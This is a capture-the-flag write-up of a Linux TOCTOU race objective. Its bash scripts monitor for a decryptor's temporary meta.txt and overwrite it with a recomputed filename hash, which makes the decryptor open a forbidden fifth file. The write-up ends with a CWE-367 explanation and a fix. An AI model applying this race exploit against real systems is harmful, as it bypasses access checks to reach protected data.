# OBJECTIVE 12 - Race Condition #
| | |
|---|---|
| **Difficulty** | ❄️❄️ |
| **Category** | Linux — TOCTOU race |
| **Tools** | Bash, `sha256sum` |
| **Weakness (CWE)** | [CWE-367 — TOCTOU](https://cwe.mitre.org/data/definitions/367.html) · report finding [**NP-12**](PENTEST-REPORT.md#np-12) |
[Direct Link](https://race.2026.holidayhackchallenge.com)


## OBJECTIVE : ##
>Rose Mold in the King's Chamber found a decryptor that opens four files and refuses the fifth. Make it open the fifth, and enter the secret word inside in your badge.



## HINT: ##
<details>
  <summary>Hint provided for Objective 12</summary>
  
>- Run the decryptor on one of the allowed files. While it's "Decrypting...", check what new files appear in the directory.
</details>


#  

## PROCEDURE : ##

Listing the contents of /home/elf revealed the decryptor and five encrypted files:

```
decrypt
file1.enc
file2.enc
file3.enc
file4.enc
file5.enc
```

Running the decryptor against the first four files worked normally:

<img width="417" height="135" alt="image" src="https://github.com/user-attachments/assets/d96f1bae-cc07-40c2-8553-0b2924bcddfa" />

But running it against `file5.enc` returns an error saying `Unknwon File`

The challenge hint suggests checking for temporary files created in the same directory as the decryptor during the 'Decrypting...' phase.  For this reason I asked ChatGPT to create a Bash polling loop that monitors the directory for any newly created files, which I placed in `script.sh`:

```bash
ls -1A > /tmp/baseline.txt

while true; do
    ls -1A | grep -Fxv -f /tmp/baseline.txt >> /tmp/newfiles.log
done
```

I ran the monitor in the background while running the decryptor:

```bash
./script.sh &
./decrypt file1.enc
sort -u /tmp/files/newfiles.log
```

This revealed that the `decrypt` binary is creating a temporary file named `meta.txt` when it attempts to decrypt a file.

Next I wanted to try looking at the contents of `meta.txt` and for that I used the following Bash loop and decrypted the file again:
```bash
(
    while true; do
        if [ -f /home/elf/meta.txt ]; then
            cp /home/elf/meta.txt /tmp/meta-captured.txt 2>/dev/null
        fi
    done
) &
```

The captured contents were:
```
file=file1.enc
hash=88bf5af78765c7994e13112bb39c5dbf98c330d41c50da16cbdcbb2ec05a85f6
```

After some trial and error I realised that the hash was simply a hash of the filename (not the file contents):

```bash
elf@localhost:~$ printf 'file1.enc' | sha256sum
88bf5af78765c7994e13112bb39c5dbf98c330d41c50da16cbdcbb2ec05a85f6 -
```
This meant that the metadata could be recreated for `file5.enc` simply by generating a SHA256 hash of its filename.  By modifying the temporary `meta.txt` created during the decryption stage of the `decrypt` binary it is possible to redirect the decryptor to `file5.enc`.  The following script (`race.sh`) was created to exploit this race condition:

```bash
#!/bin/bash

cd /home/elf || exit 1

HASH=$(printf 'file5.enc' | sha256sum | cut -d' ' -f1)

while true; do
    if [ -f meta.txt ]; then
        printf 'file=file5.enc\nhash=%s\n' "$HASH" > meta.txt
        break
    fi
done
```

The script works by continuously checking for `meta.txt` and, as soon as it appears, it replaces its contents with the filename and corresponding sha256 hash for `file5.enc`.

```
elf@localhost:~$ chmod +x race.sh
elf@localhost:~$ ./race.sh &
elf@localhost:~$ ./decrypt file1.enc
=== Santa Secure Decryptor ===
Decrypting...
snowcap

Done.
```
<img width="397" height="196" alt="image" src="https://github.com/user-attachments/assets/70a8b890-641c-4cf9-b76b-b4d6b601acf9" />

This reveals the secret word we're looking for: **snowcap**

This challenge demonstrates a **Time-of-Check to Time-of-Use (TOCTOU)** race condition.  The decryptor initially accepts an authorized filename but relies on a temporary metadata file that can be modified before it is subsequently used.  The SHA-256 hash does not provide meaningful protection against this attack because it is derived entirely from the filename and can be recalculated by an attacker.

Security decisions should not rely on mutable temporary files without appropriate protections. The decryptor should retain a trusted reference to the authorized file and prevent untrusted modifications between validation and use.


 #
[<<< Previous Objective (11 - 5n4ck3y)](OBJECTIVE%2011%20-%205n4ck3y.md)|.........................................................| [Next Objective (13 - Cold Trail) >>>](OBJECTIVE%2013%20-%20Cold%20Trail.md)|
:-|--|-:
